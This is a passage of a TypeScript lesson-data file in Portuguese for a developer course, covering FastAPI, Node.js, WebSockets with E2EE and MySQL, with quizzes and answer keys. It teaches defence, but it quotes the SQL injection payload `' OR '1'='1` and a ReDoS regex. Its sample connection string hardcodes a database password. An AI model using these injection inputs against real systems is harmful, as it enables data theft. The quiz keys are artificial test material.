            description: 'Injeção de dependência limpa com pool resiliente e verificação de escopo JWT.',
            code: `from typing import AsyncGenerator
from fastapi import Depends, HTTPException, status
from fastapi.security import HTTPBearer, HTTPAuthorizationCredentials
from sqlalchemy.ext.asyncio import AsyncSession, async_sessionmaker, create_async_engine

engine = create_async_engine(
    "mysql+aiomysql://app_user:secret@db.internal:3306/orgplace",
    pool_size=5,
    max_overflow=5,
    pool_pre_ping=True,
    pool_recycle=1800,
)
SessionLocal = async_sessionmaker(engine, expire_on_commit=False)
bearer_scheme = HTTPBearer()

async def get_db() -> AsyncGenerator[AsyncSession, None]:
    async with SessionLocal() as session:
        yield session

async def require_verified_user(
    creds: HTTPAuthorizationCredentials = Depends(bearer_scheme),
) -> str:
    claims = verify_jwt_hs256(creds.credentials)
    if claims.get("scope") != "full":
        raise HTTPException(status_code=status.HTTP_403_FORBIDDEN, detail="2FA pendente")
    return claims["sub"]`,
            securityTip: 'O FastAPI gera o schema OpenAPI 3.1 automaticamente: o time de frontend pode rodar `openapi-typescript` para gerar interfaces TypeScript 100% sincronizadas com o backend Python!',
          },
        ],
        proTips: [
          'Desative `/docs` e `/openapi.json` públicos em ambientes de produção críticos (`openapi_url=None` quando `ENV == "production"`), ou proteja-os atrás de autenticação interna.',
        ],
        officialDocs: [
          {
            title: 'SQLAlchemy 2.0 Asynchronous I/O (asyncio)',
            url: 'https://docs.sqlalchemy.org/en/20/orm/extensions/asyncio.html',
            provider: 'SQLAlchemy Docs',
          },
        ],
        challenge: {
          id: 'challenge:python-3',
          prompt: 'Por que `pool_pre_ping=True` e `pool_recycle=1800` são indispensáveis ao conectar um backend Python/Java a um banco MySQL gerenciado na nuvem?',
          codeContext: 'create_async_engine(DB_URL, pool_pre_ping=True, pool_recycle=1800)',
          options: [
            {
              id: 'a',
              text: 'Para desativar a verificação de senha SSL do MySQL.',
              explanation: 'Incorreto: nada tem a ver com desativar SSL (o que seria inseguro).',
            },
            {
              id: 'b',
              text: 'Porque proxies de nuvem encerram conexões TCP ociosas; o pre_ping testa e renova conexões mortas antes da query falhar em produção.',
              explanation: 'Correto! Evita erros 500 intermitentes após minutos sem tráfego.',
            },
            {
              id: 'c',
              text: 'Para permitir compartilhar a mesma AsyncSession global entre todas as rotas.',
              explanation: 'Incorreto: AsyncSession nunca deve ser global.',
            },
          ],
          correctOptionId: 'b',
          expReward: 250,
        },
      },
    ],
  },

  // =========================================================================
  // 3. BACKEND JAVASCRIPT / TYPESCRIPT, WEBSOCKETS & E2EE
  // =========================================================================
  {
    id: 'js-backend',
    shortName: 'JavaScript / TS',
    title: 'Backend JS/TS, WebSockets & Integração Full-Stack',
    subtitle: 'Event Loop V8, Worker Threads, Fastify/NestJS, Zod, Rate Limiting e WebSockets em tempo real com E2EE.',
    accentColor: '#2f81f7',
    badgeLabel: 'Node.js • TypeScript • WebSockets',
    iconKey: 'javascript',
    marketFocus: 'Sistemas colaborativos em tempo real, BFFs (Backend-for-Frontend), SaaS modernos e gateways de baixa latência.',
    coreTechnologies: ['Node.js LTS', 'TypeScript Strict', 'Fastify / NestJS', 'Zod Validation', 'Worker Threads', 'WebSockets & E2EE'],
    lessons: [
      {
        id: 'js-event-loop-workers-zod',
        trackId: 'js-backend',
        order: 1,
        title: 'Event Loop V8, Streams com Backpressure, Worker Threads e Zod',
        category: 'Fundamentos',
        estimatedMinutes: 25,
        expReward: 120,
        summary: 'Como o Node.js processa milhares de conexões na thread principal, o perigo do Event Loop Blocking (ReDoS/JSON gigante), Worker Threads e validação runtime com Zod.',
        deepDiveSections: [
          {
            heading: 'Dominando o Event Loop e Evitando Bloqueios Fatais (ReDoS)',
            content:
              'O Node.js executa seu código JavaScript em uma única thread principal apoiada pela `libuv`. Se uma rota executa um `JSON.parse` de 50MB ou uma Regex mal escrita com backtracking catastrófico (**ReDoS**, ex: `(a+)+$`), **todos os clientes conectados param de receber respostas**, inclusive pings de Health Check! Para processamento pesado de CPU, delegue para **`node:worker_threads`** (que rodam em threads reais do SO com V8 isolado e `SharedArrayBuffer` / `MessagePort`). Para arquivos e payloads grandes, use `stream.pipeline` que aplica **Backpressure** automático (pausa a leitura se a escrita estiver mais lenta).',
            keyTakeaways: [
              'Monitore `monitorEventLoopDelay` (`node:perf_hooks`) em produção; latência de loop > 50ms indica código bloqueante.',
              'TypeScript desaparece após a compilação! Sempre valide `req.body` em runtime com **Zod** ou JSON Schema (Fastify Ajv).',
            ],
          },
        ],
        codeExamples: [
          {
            id: 'node-zod-middleware-code',
            title: 'Middleware de Validação Estrita com Zod + Prevenção de Prototype Pollution',
            language: 'typescript',
            description: 'Valida contratos HTTP em runtime garantindo tipos estáticos e sanitização contra chaves maliciosas.',
            code: `import { z } from 'zod';
import type { FastifyInstance } from 'fastify';

// .strict() rejeita qualquer campo extra (__proto__, constructor, isAdmin, etc.)
const CreateStudyInviteSchema = z
  .object({
    roomName: z.string().trim().min(3).max(80),
    maxMembers: z.number().int().min(2).max(10).default(4),
    peerLanguage: z.enum(['pt-BR', 'en', 'es', 'fr', 'de']),
  })
  .strict();

export async function registerInviteRoutes(app: FastifyInstance) {
  app.post('/api/invites', async (request, reply) => {
    const parsed = CreateStudyInviteSchema.safeParse(request.body);
    if (!parsed.success) {
      return reply.status(400).send({
        error: 'VALIDATION_ERROR',
        issues: parsed.error.issues.map((i) => ({ path: i.path.join('.'), message: i.message })),
      });
    }
    const { roomName, maxMembers, peerLanguage } = parsed.data;
    return reply.status(201).send({ roomName, maxMembers, peerLanguage });
  });
}`,
            securityTip: 'Usar .strict() no Zod evita Mass Assignment e Prototype Pollution em merges de objetos no JavaScript!',
          },
        ],
        proTips: [
          'O Fastify valida e serializa JSON usando schemas pré-compilados (`fast-json-stringify`), entregando até 2x–3x menos uso de CPU que Express puro em containers limitados.',
        ],
        officialDocs: [
          {
            title: 'Node.js Official Guide: Don’t Block the Event Loop',
            url: 'https://nodejs.org/en/learn/asynchronous-work/dont-block-the-event-loop',
            provider: 'Node.js Docs',
          },
          {
            title: 'Zod TypeScript-First Schema Validation',
            url: 'https://zod.dev/',
            provider: 'Zod Docs',
          },
        ],
        challenge: {
          id: 'challenge:js-1',
          prompt: 'Por que usar apenas `const body = req.body as CreateUserDto` no TypeScript NÃO protege um backend Node.js contra payloads maliciosos?',
          codeContext: 'const body = req.body as { email: string; role?: "user" };',
          options: [
            {
              id: 'a',
              text: 'Porque `as` é apagado na compilação para JS; em runtime um atacante pode enviar tipos errados ou campos extras sem qualquer checagem.',
              explanation: 'Exato! Tipos TypeScript existem apenas em tempo de compilação. Em runtime é obrigatório validar com Zod, TypeBox ou Ajv.',
            },
            {
              id: 'b',
              text: 'Porque o operador `as` desativa o HTTPS do servidor Node.',
              explanation: 'Incorreto: `as` não altera transporte TLS.',
            },
            {
              id: 'c',
              text: 'Porque o V8 converte todos os objetos em arrays automaticamente.',
              explanation: 'Incorreto.',
            },
          ],
          correctOptionId: 'a',
          expReward: 250,
        },
      },
      {
        id: 'js-websockets-e2ee-realtime',
        trackId: 'js-backend',
        order: 2,
        title: 'WebSockets Profissionais, Backpressure, Heartbeats e Criptografia E2EE',
        category: 'Dados, ETL & Tempo Real',
        estimatedMinutes: 35,
        expReward: 120,
        summary: 'Como o protocolo WebSocket (RFC 6455) faz upgrade HTTP 101, mantém conexões vivas em proxies como Render/Nginx, controla memória e implementa Criptografia Ponta a Ponta (ECDH + AES-256-GCM).',
        deepDiveSections: [
          {
            heading: 'Como Funcionam WebSockets por Dentro (HTTP 101 Upgrade, Heartbeats e Backpressure)',
            content:
              'Diferente do HTTP tradicional (onde o cliente abre uma requisição e aguarda resposta), o **WebSocket (RFC 6455)** inicia com um handshake HTTP `Connection: Upgrade` e `Upgrade: websocket` (status `101 Switching Protocols`), mantendo um canal TCP **full-duplex** persistente de baixíssimo overhead (2 a 14 bytes de cabeçalho por frame). Em produção na nuvem (como Render, Cloudflare ou AWS ALB), proxies encerram conexões TCP silenciosas após **55–60 segundos**! Por isso, todo WebSocket profissional precisa de **Heartbeat Ping/Pong a cada 25 segundos**, limite estrito de `maxPayload` (ex: `16 KB`) e checagem de `ws.bufferedAmount` para derrubar consumidores lentos antes de estourar a RAM.',
            keyTakeaways: [
              'Valide o token JWT já no handshake de conexão e revalide a expiração periodicamente.',
              'Sempre configure reconexão no frontend com **Exponential Backoff + Jitter aleatório** (`min(30s, 1s * 2^attempt + random)`) para evitar Thundering Herd caso o servidor reinicie!',
            ],
          },
          {
            heading: 'Criptografia de Ponta a Ponta (E2EE) em Chats sobre WebSockets',
            content:
              'TLS (`wss://`) criptografa apenas o trânsito cliente ↔ servidor, mas o servidor ainda veria a mensagem aberta. Na **Criptografia de Ponta a Ponta (E2EE)** — usada exatamente no chat do **OrganizationPlace** — cada dispositivo gera um par de chaves assimétricas **ECDH P-256** (`WebCrypto`). Ao aceitar um convite, os pares trocam apenas suas chaves públicas, derivam localmente a mesma chave simétrica de 256 bits via **HKDF-SHA256** e cifram cada mensagem no cliente com **AES-256-GCM** antes de enviá-la pelo WebSocket. O backend atua como um relay cego: só enxerga `{ ciphertext, iv, roomId }` e rejeita qualquer pacote que contenha texto claro!',
            keyTakeaways: [
              'Nunca reutilize o mesmo `IV` (nonce de 96 bits) com a mesma chave no `AES-GCM` — gere `crypto.getRandomValues(new Uint8Array(12))` a cada mensagem.',
              'Para tradução automática sem quebrar E2EE, traduza **após a descriptografia local** no dispositivo receptor!',
            ],
          },
        ],
        codeExamples: [
          {
            id: 'ws-server-heartbeat-e2ee-code',
            title: 'Servidor WebSocket Resiliente com Limite de Buffer, Heartbeat 25s e Relay E2EE',
            language: 'typescript',
            description: 'Implementação pronta para produção usando `ws` com proteção de memória, autenticação e proibição de texto plano.',
            code: `import { WebSocketServer, WebSocket } from 'ws';
import type { IncomingMessage } from 'node:http';

interface AliveSocket extends WebSocket {
  isAlive: boolean;
  userId: string;
}

export function attachHardenedWebSocket(server: import('node:http').Server) {
  const wss = new WebSocketServer({
    server,
    path: '/ws/chat',
    maxPayload: 16 * 1024, // Teto rígido de 16KB protege containers de 512MB RAM
  });

  wss.on('connection', (rawWs: WebSocket, req: IncomingMessage) => {
    const ws = rawWs as AliveSocket;
    const url = new URL(req.url ?? '', 'http://localhost');
    const user = verifyJwtOrNull(url.searchParams.get('token'));
    if (!user) {
      ws.close(1008, 'Policy Violation: Invalid JWT');
      return;
    }

    ws.userId = user.sub;
    ws.isAlive = true;
    ws.on('pong', () => { ws.isAlive = true; });

    ws.on('message', (rawBuffer) => {
      const frame = JSON.parse(rawBuffer.toString('utf-8'));
      if ('plaintext' in frame || !frame.ciphertext || !frame.iv) {
        ws.send(JSON.stringify({ type: 'ERROR', reason: 'E2EE ciphertext & iv required' }));
        return;
      }

      // Fan-out com proteção de Backpressure
      for (const client of wss.clients as Set<AliveSocket>) {
        if (client.readyState === WebSocket.OPEN && client.bufferedAmount < 64 * 1024) {
          client.send(JSON.stringify({ ...frame, senderId: ws.userId }));
        }
      }
    });
  });

  // Heartbeat a cada 25s mantém conexão viva no proxy do Render e limpa sockets zumbis
  const timer = setInterval(() => {
    for (const client of wss.clients as Set<AliveSocket>) {
      if (!client.isAlive) { client.terminate(); continue; }
      client.isAlive = false;
      client.ping();
    }
  }, 25_000);

  wss.on('close', () => clearInterval(timer));
}`,
            securityTip: 'Checar client.bufferedAmount < 64KB evita que um único cliente com internet travada acumule megabytes de fila na memória RAM do servidor!',
          },
        ],
        proTips: [
          'Vincule metadados críticos (`roomId`, `senderId`, `sourceLang`) como `additionalData` (AAD) no `AES-256-GCM` para impedir ataques de replay de cifra entre salas diferentes.',
        ],
        officialDocs: [
          {
            title: 'MDN WebSockets API & Protocol Guide',
            url: 'https://developer.mozilla.org/en-US/docs/Web/API/WebSockets_API',
            provider: 'MDN Web Docs',
          },
          {
            title: 'MDN Web Crypto API — SubtleCrypto ECDH & AES-GCM',
            url: 'https://developer.mozilla.org/en-US/docs/Web/API/SubtleCrypto',
            provider: 'MDN Web Docs',
          },
        ],
        challenge: {
          id: 'challenge:js-2',
          prompt: 'Em um chat com Criptografia de Ponta a Ponta (E2EE) e opção de Tradução Automática para colegas estrangeiros, onde a descriptografia e a tradução devem ocorrer?',
          codeContext: '// Fluxo: Remetente -> WebSocket Server -> Destinatário',
          options: [
            {
              id: 'a',
              text: 'O servidor WebSocket guarda a chave privada de todos, descriptografa a mensagem no backend, traduz e recriptografa.',
              explanation: 'Isso quebra completamente o conceito de Ponta a Ponta (E2EE)! Se o servidor possui a chave privada, não é E2EE.',
            },
            {
              id: 'b',
              text: 'As chaves privadas nunca saem dos dispositivos; o servidor só retransmite { ciphertext, iv } e a tradução ocorre no cliente após descriptografar localmente.',
              explanation: 'Correto! O backend permanece criptograficamente cego ao conteúdo, preservando E2EE real e privacidade.',
            },
            {
              id: 'c',
              text: 'Usar apenas Base64 no WebSocket sem chaves.',
              explanation: 'Incorreto: Base64 não oferece nenhuma confidencialidade.',
            },
          ],
          correctOptionId: 'b',
          expReward: 250,
        },
      },
      {
        id: 'js-frontend-backend-security-middlewares',
        trackId: 'js-backend',
        order: 3,
        title: 'Integração Frontend ↔ Backend: Refresh Queue, Middlewares, Helmet e Rate Limit',
        category: 'Segurança & Produção',
        estimatedMinutes: 25,
        expReward: 120,
        summary: 'Como coordenar renovação silenciosa de JWT sem Race Conditions no React Native, headers de segurança HTTP e cache offline-first para celulares antigos.',
        deepDiveSections: [
          {
            heading: 'Evitando Race Conditions no Refresh Token e Otimizando para Celulares Fracos',
            content:
              'Quando um app React Native dispara 4 requisições simultâneas (`Promise.all`) após o `accessToken` de 15 minutos expirar, um cliente ingênuo chama `/api/auth/refresh` 4 vezes ao mesmo tempo — invalidando os tokens rotacionados! O padrão profissional usa uma **Single-Flight Refresh Promise**: a primeira resposta `401` inicia a renovação e as outras 3 aguardam a mesma Promise antes de repetir a chamada. Em dispositivos antigos (1–2GB RAM), minimize re-renders dividindo estados de UI, use `FlatList` virtualizada e desative animações pesadas quando `AccessibilityInfo.isReduceMotionEnabled()` estiver ativo.',
            keyTakeaways: [
              'Paralelize requisições independentes com `Promise.all` para eliminar cascatas (waterfalls) de rede.',
              'Sanitize qualquer conteúdo dinâmico antes de renderizar HTML para eliminar XSS.',
            ],
          },
        ],
        codeExamples: [
          {
            id: 'ts-singleflight-refresh',
            title: 'Cliente HTTP Resiliente com Single-Flight JWT Refresh e Timeout',
            language: 'typescript',
            description: 'Padrão utilizado em apps mobile/web de grande escala para renovar tokens sem corridas de concorrência.',
            code: `let inflightRefresh: Promise<string | null> | null = null;

export async function fetchWithAuth(url: string, init: RequestInit, getTokens: () => { access: string; refresh: string }, saveAccess: (t: string) => void) {
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), 8000);

  try {
    const res = await fetch(url, {
      ...init,
      signal: controller.signal,
      headers: { ...init.headers, Authorization: \`Bearer \${getTokens().access}\` },
    });

    if (res.status !== 401) return res;

    // Single-flight: múltiplas chamadas 401 compartilham 1 única renovação!
    if (!inflightRefresh) {
      inflightRefresh = renewAccessToken(getTokens().refresh).finally(() => {
        inflightRefresh = null;
      });
    }
    const freshAccess = await inflightRefresh;
    if (!freshAccess) throw new Error('SESSION_EXPIRED');
    saveAccess(freshAccess);

    return fetch(url, {
      ...init,
      headers: { ...init.headers, Authorization: \`Bearer \${freshAccess}\` },
    });
  } finally {
    clearTimeout(timer);
  }
}`,
            securityTip: 'Sempre use AbortController com timeout em chamadas fetch: conexões "penduradas" em redes móveis instáveis esgotam sockets no navegador/app.',
          },
        ],
        proTips: [
          'Combine `Cache-Control: stale-while-revalidate` com persistência local enxuta para que o usuário estude trilhas instantaneamente mesmo em 3G fraco.',
        ],
        officialDocs: [
          {
            title: 'React Native Performance & FlatList Optimization',
            url: 'https://reactnative.dev/docs/performance',
            provider: 'React Native Docs',
          },
        ],
        challenge: {
          id: 'challenge:js-3',
          prompt: 'Quando 5 requisições paralelas recebem HTTP 401 porque o accessToken acabou de expirar, qual padrão evita que 4 delas falhem ao tentar rotacionar o mesmo refreshToken?',
          codeContext: 'if (res.status === 401) { /* ... */ }',
          options: [
            {
              id: 'a',
              text: 'Aumentar a validade do accessToken para 10 anos sem expiração.',
              explanation: 'Inseguro: tokens eternos amplificam qualquer vazamento.',
            },
            {
              id: 'b',
              text: 'Usar uma Promise compartilhada (Single-Flight Refresh Queue) para que apenas 1 chamada renove o token e as demais aguardem o novo token.',
              explanation: 'Correto! Elimina a condição de corrida e economiza CPU/rede.',
            },
            {
              id: 'c',
              text: 'Deslogar o usuário imediatamente a cada 15 minutos.',
              explanation: 'Péssima experiência de usuário.',
            },
          ],
          correctOptionId: 'b',
          expReward: 250,
        },
      },
    ],
  },

  // =========================================================================
  // 4. BANCOS DE DADOS: MYSQL RELACIONAL & ARQUITETURA POLIGLOTA
  // =========================================================================
  {
    id: 'databases-mysql',
    shortName: 'MySQL & Dados',
    title: 'Bancos de Dados: MySQL Relacional & Poliglota',
    subtitle: 'Domínio profundo de MySQL 8 (InnoDB, B+Tree, EXPLAIN, ACID, MVCC, SQLi) + comparativo real com PostgreSQL, Firestore e Redis.',
    accentColor: '#39c5cf',
    badgeLabel: 'MySQL 8 • SQL • NoSQL',
    iconKey: 'database',
    marketFocus: 'Modelagem relacional sólida, tuning de queries lentas, consistência transacional financeira e persistência poliglota.',
    coreTechnologies: ['MySQL 8.4 InnoDB', 'B+Tree Composite Indexes', 'EXPLAIN ANALYZE', 'ACID & MVCC', 'PostgreSQL', 'Firebase Firestore & Redis'],
    lessons: [
      {
        id: 'mysql-innodb-indexes-explain',
        trackId: 'databases-mysql',
        order: 1,
        title: 'MySQL 8 Relacional Profundo: InnoDB, Normalização, Índices B+Tree e EXPLAIN',
        category: 'Fundamentos',
        estimatedMinutes: 30,
        expReward: 120,
        summary: 'Como o engine InnoDB organiza páginas de 16KB ao redor da Primary Key (Clustered Index), regra do prefixo à esquerda em índices compostos e diagnóstico com EXPLAIN ANALYZE.',
        deepDiveSections: [
          {
            heading: 'Arquitetura InnoDB e Por Que UUID Aleatório Fragmenta o MySQL',
            content:
              'No **MySQL 8 (engine InnoDB)**, a própria tabela física no disco **é** a árvore B+Tree da `PRIMARY KEY` (**Clustered Index**), organizada em páginas de 16KB. Se você usa `UUID v4` totalmente aleatório em `CHAR(36)` como chave primária em tabelas de milhões de linhas, cada `INSERT` cai no meio de uma página já cheia, causando **Page Splits**, fragmentação severa de disco e desperdício de Buffer Pool! No MySQL profissional, use **`BIGINT UNSIGNED AUTO_INCREMENT`** ou **`UUID v7` ordenável por tempo** armazenado em `BINARY(16)` (`UUID_TO_BIN(uuid, 1)`).',
            keyTakeaways: [
              'Sempre use charset `utf8mb4` (nunca o antigo `utf8` do MySQL que só aceita 3 bytes e quebra caracteres modernos!).',
              'Aplique as Formas Normais (1NF, 2NF, 3NF) para eliminar anomalias de atualização, desnormalizando apenas com medição real.',
            ],
          },
          {
            heading: 'Índices Compostos B+Tree, Regra do Prefixo à Esquerda e Covering Index',
            content:
              'Um índice composto `INDEX idx_user_status_created (user_id, status, created_at)` ordena primeiro por `user_id`, depois por `status` e por último por `created_at`. Pela **Regra do Prefixo à Esquerda**, ele acelera buscas por `(user_id)`, `(user_id, status)` e `(user_id, status, created_at)`, mas **NÃO** é usado se o `WHERE` filtrar apenas por `status`! Além disso, envolver a coluna em função (`WHERE YEAR(created_at) = 2026`) cega o índice — reescreva sempre como intervalo SARGable: `WHERE created_at >= "2026-01-01" AND created_at < "2027-01-01"`.',
            keyTakeaways: [
              'Rode `EXPLAIN ANALYZE SELECT ...` antes de subir qualquer query nova para produção: evite `type: ALL` (Full Table Scan) e `Using filesort` em tabelas grandes.',
            ],
          },
        ],
        codeExamples: [
          {
            id: 'mysql-schema-btree-code',
            title: 'Schema MySQL 8 Profissional + Query SARGable com Covering Index',
            language: 'sql',
            description: 'DDL otimizado para InnoDB com chaves estrangeiras, constraints de integridade e índice composto sem Full Table Scan.',
            code: `CREATE TABLE users (
    id BIGINT UNSIGNED NOT NULL AUTO_INCREMENT,
    email_hmac CHAR(64) NOT NULL,
    full_name VARCHAR(120) NOT NULL,
    password_bcrypt VARCHAR(72) NOT NULL,
    created_at TIMESTAMP NOT NULL DEFAULT CURRENT_TIMESTAMP,
    PRIMARY KEY (id),
    UNIQUE KEY uk_users_email_hmac (email_hmac)
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_0900_ai_ci;

CREATE TABLE study_completions (
    id BIGINT UNSIGNED NOT NULL AUTO_INCREMENT,
    user_id BIGINT UNSIGNED NOT NULL,
    track_slug VARCHAR(40) NOT NULL,
    activity_code VARCHAR(64) NOT NULL,
    exp_awarded SMALLINT UNSIGNED NOT NULL,
    completed_at TIMESTAMP NOT NULL DEFAULT CURRENT_TIMESTAMP,
    PRIMARY KEY (id),
    -- Garante no nível do banco que nenhuma atividade gere EXP duplicado em race conditions!
    UNIQUE KEY uk_user_activity (user_id, activity_code),
    -- Covering index para a dashboard semanal (user_id + intervalo de data + exp_awarded)
    KEY idx_dashboard_weekly (user_id, completed_at, exp_awarded),
    CONSTRAINT fk_completions_user
        FOREIGN KEY (user_id) REFERENCES users (id) ON DELETE RESTRICT
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_0900_ai_ci;

-- Diagnóstico real de performance no MySQL 8:
EXPLAIN ANALYZE
SELECT DATE(completed_at) AS study_day, SUM(exp_awarded) AS daily_exp
FROM study_completions
WHERE user_id = 42
  AND completed_at >= CURRENT_TIMESTAMP - INTERVAL 7 DAY
GROUP BY DATE(completed_at);`,
            securityTip: 'A constraint UNIQUE KEY uk_user_activity (user_id, activity_code) protege a regra de negócio mesmo que duas requisições cheguem no exato mesmo microssegundo em instâncias diferentes do backend!',
          },
        ],
        proTips: [
          'Evite `SELECT *` em tabelas largas: quando todas as colunas do `SELECT` já estão no índice (`idx_dashboard_weekly`), o MySQL responde direto da B+Tree (`Using index`) sem tocar nas páginas de dados!',
        ],
        officialDocs: [
          {
            title: 'MySQL 8.4 Optimization and Indexes (Multiple-Column Indexes)',
            url: 'https://dev.mysql.com/doc/refman/8.4/en/multiple-column-indexes.html',
            provider: 'MySQL Official Docs',
          },
          {
            title: 'MySQL 8.4 Obtaining Execution Plan Information (EXPLAIN ANALYZE)',
            url: 'https://dev.mysql.com/doc/refman/8.4/en/explain.html',
            provider: 'MySQL Official Docs',
          },
        ],
        challenge: {
          id: 'challenge:db-1',
          prompt: 'Dada uma tabela MySQL com 20 milhões de linhas e o índice `INDEX idx_orders (customer_id, status, created_at)`, qual consulta aproveita esse índice B+Tree com máxima eficiência?',
          codeContext: '-- Índice existente: (customer_id, status, created_at)',
          options: [
            {
              id: 'a',
              text: 'SELECT * FROM orders WHERE status = "PAID";',
              explanation: 'Não usa o índice! Falta a primeira coluna à esquerda (`customer_id`).',
            },
            {
              id: 'b',
              text: 'SELECT id, total FROM orders WHERE customer_id = 910 AND status = "PAID" AND created_at >= "2026-12-01";',
              explanation: 'Correto! Respeita a ordem exata do prefixo à esquerda (igualdades em customer_id e status seguidas de range SARGable em created_at).',
            },
            {
              id: 'c',
              text: 'SELECT * FROM orders WHERE customer_id = 910 AND MONTH(created_at) = 12;',
              explanation: 'Subótimo: aplicar a função MONTH() na coluna impede o range scan eficiente na terceira coluna do índice.',
            },
          ],
          correctOptionId: 'b',
          expReward: 250,
        },
      },
      {
        id: 'mysql-acid-transactions-sqli',
        trackId: 'databases-mysql',
        order: 2,
        title: 'Transações ACID, MVCC, Locking Financeiro e Blindagem contra SQL Injection',
        category: 'Segurança & Produção',
        estimatedMinutes: 30,
        expReward: 120,
        summary: 'Atomicidade, níveis de isolamento no MySQL (`REPEATABLE READ` vs `READ COMMITTED`), `SELECT ... FOR UPDATE` contra Lost Updates e Prepared Statements.',
        deepDiveSections: [
          {
            heading: 'ACID, MVCC e Prevenção de Saldo Negativo Concorrente (Lost Update)',
            content:
              'Imagine um usuário com `400 EXP` clicando duas vezes simultaneamente para comprar duas bordas de `300 EXP`. Se o código fizer `SELECT available_exp` em Java/Python, checar `>= 300` em memória e depois rodar `UPDATE`, ambas as transações lerão `400` e o usuário comprará 600 EXP tendo só 400 (**Race Condition / Lost Update**)! No MySQL InnoDB, resolvemos isso dentro de uma transação ACID com **bloqueio pessimista de linha** (`SELECT available_exp FROM user_wallet WHERE user_id = ? FOR UPDATE`) ou **update atômico condicional** (`UPDATE user_wallet SET available_exp = available_exp - ? WHERE user_id = ? AND available_exp >= ?`, verificando `affectedRows == 1`).',
            keyTakeaways: [
              'Mantenha transações curtas! Jamais chame uma API HTTP externa (e-mail, gateway) no meio de um `BEGIN ... COMMIT` no MySQL.',
              'Sempre ordene locks na mesma sequência de IDs para evitar `Deadlock found when trying to get lock`.',
            ],
          },
          {
            heading: 'Erradicando SQL Injection: Prepared Statements e Princípio do Menor Privilégio',
            content:
              'Concatenar entrada do usuário em SQL (`"SELECT * FROM users WHERE email = \'" + email + "\'"`) permite que `\' OR \'1\'=\'1` vaze toda a base. Com **Prepared Statements** (`?` no JDBC, `%s` no driver MySQL Python), o protocolo binário do MySQL compila a árvore sintática do comando **antes** de receber os parâmetros — tornando matematicamente impossível que um dado vire comando SQL. Para `ORDER BY` dinâmico (onde placeholders não se aplicam a nomes de colunas), valide contra um `Set` fixo (allowlist) no código.',
            keyTakeaways: [
              'A aplicação web nunca deve conectar no MySQL com o usuário `root`! Crie um usuário dedicado apenas com `SELECT, INSERT, UPDATE, DELETE` (sem `DROP` ou `FILE`).',
            ],
          },
        ],
        codeExamples: [
          {
            id: 'mysql-atomic-transaction-code',
            title: 'Compra Atômica Segura contra Race Condition no MySQL 8 (SQL + JDBC)',
            language: 'sql',
            description: 'Transação curta e atômica que impede saldo negativo mesmo sob 500 requisições simultâneas.',
            code: `START TRANSACTION;

-- Debita atomicamente APENAS se o saldo atual for suficiente (lock exclusivo apenas na linha do usuário)
UPDATE user_progress
SET available_exp = available_exp - 300,
    updated_at = CURRENT_TIMESTAMP
WHERE user_id = ?
  AND available_exp >= 300;

-- No backend: se rowsAffected == 0, faz ROLLBACK imediato (saldo insuficiente)!
INSERT INTO user_unlocked_items (user_id, item_code, cost_paid)
VALUES (?, ?, 300);

COMMIT;`,
            securityTip: 'Este padrão de UPDATE condicional (`WHERE user_id = ? AND available_exp >= ?`) elimina janelas de TOCTOU (Time-of-Check to Time-of-Use) com custo mínimo de lock!',
          },
        ],
        proTips: [
          'Dimensione o pool HikariCP com moderação: `10` a `20` conexões bem indexadas no MySQL superam `200` conexões brigando por lock de disco e CPU!',
        ],
        officialDocs: [
          {
            title: 'MySQL 8.4 InnoDB Transaction Model and Locking',
            url: 'https://dev.mysql.com/doc/refman/8.4/en/innodb-transaction-model.html',
            provider: 'MySQL Official Docs',
          },
          {
            title: 'OWASP SQL Injection Prevention Cheat Sheet',
            url: 'https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html',
            provider: 'OWASP',
          },
        ],
        challenge: {
          id: 'challenge:db-2',
          prompt: 'Precisamos permitir que o frontend escolha ordenar uma listagem por `created_at` ou `exp_awarded`, mas Prepared Statements não aceitam `?` como nome de coluna no `ORDER BY`. Qual é a solução segura?',
          codeContext: 'GET /api/activities?sort=created_at',
          options: [
            {
              id: 'a',
              text: 'Concatenar `req.query.sort` direto na string SQL após remover espaços.',
              explanation: 'Vulnerável a SQL Injection booleano/time-based sem espaços (ex: usando comentários `/**/` ou funções).',
            },
            {
              id: 'b',
              text: 'Mapear o parâmetro contra uma Allowlist estrita (Map/enum fixo no servidor) e rejeitar qualquer outro valor com HTTP 400.',
              explanation: 'Correto! Apenas literais constantes definidas pelo próprio código do servidor entram no SQL.',
            },
            {
              id: 'c',
              text: 'Conectar ao MySQL como root com múltiplos statements habilitados.',
              explanation: 'Extremamente inseguro: agrava o impacto de qualquer falha para controle total do servidor.',
            },
          ],
          correctOptionId: 'b',
          expReward: 250,
        },
      },
      {
        id: 'databases-polyglot-postgres-firestore-redis',
        trackId: 'databases-mysql',
        order: 3,
        title: 'Persistência Poliglota: MySQL vs PostgreSQL vs Cloud Firestore vs Redis',
        category: 'Implementação & Frameworks',
        estimatedMinutes: 25,
        expReward: 120,
        summary: 'Quando escolher MySQL relacional, PostgreSQL (JSONB/pgvector), Firebase Cloud Firestore (tempo real & Security Rules) ou Redis (Cache-Aside & Rate Limit) — com código real de cada um.',
        deepDiveSections: [
          {
            heading: 'Critérios Reais de Arquitetura: Relacional vs Documento vs In-Memory',
            content:
              'Engenheiros seniores não escolhem banco por modismo, mas pelo padrão de acesso e consistência:\n• **MySQL 8**: excelente throughput de leitura/escrita OLTP, replicação simples, baixíssimo overhead operacional para domínios relacionais claros (usuários, pedidos, matrículas, razão contábil).\n• **PostgreSQL**: brilha quando você precisa de queries analíticas complexas, índices GIN sobre `JSONB`, Row-Level Security nativa no banco ou busca vetorial (`pgvector`).\n• **Firebase Cloud Firestore** (usado neste projeto!): banco NoSQL de documentos serverless com sincronização em tempo real (`onSnapshot`), escalabilidade horizontal automática e regras declarativas (`firestore.rules`), onde modelamos documentos já prontos para a tela evitando JOINs.\n• **Redis**: armazenamento chave-valor em RAM (`<1ms`) ideal para **Cache-Aside**, contadores de Rate Limit (`INCR` + `EXPIRE`) e filas efêmeras.',
            keyTakeaways: [
              'No Firestore, separe sempre dados sensíveis (`users/{uid}` dono-apenas) de perfis públicos (`publicProfiles/{uid}`) porque regras de leitura se aplicam ao documento inteiro!',
              'No Redis, adicione **Jitter aleatório no TTL** (`3600s + random(0..300s)`) para evitar Cache Stampede (mil chaves expirando no mesmo segundo e derrubando o MySQL).',
            ],
          },
        ],
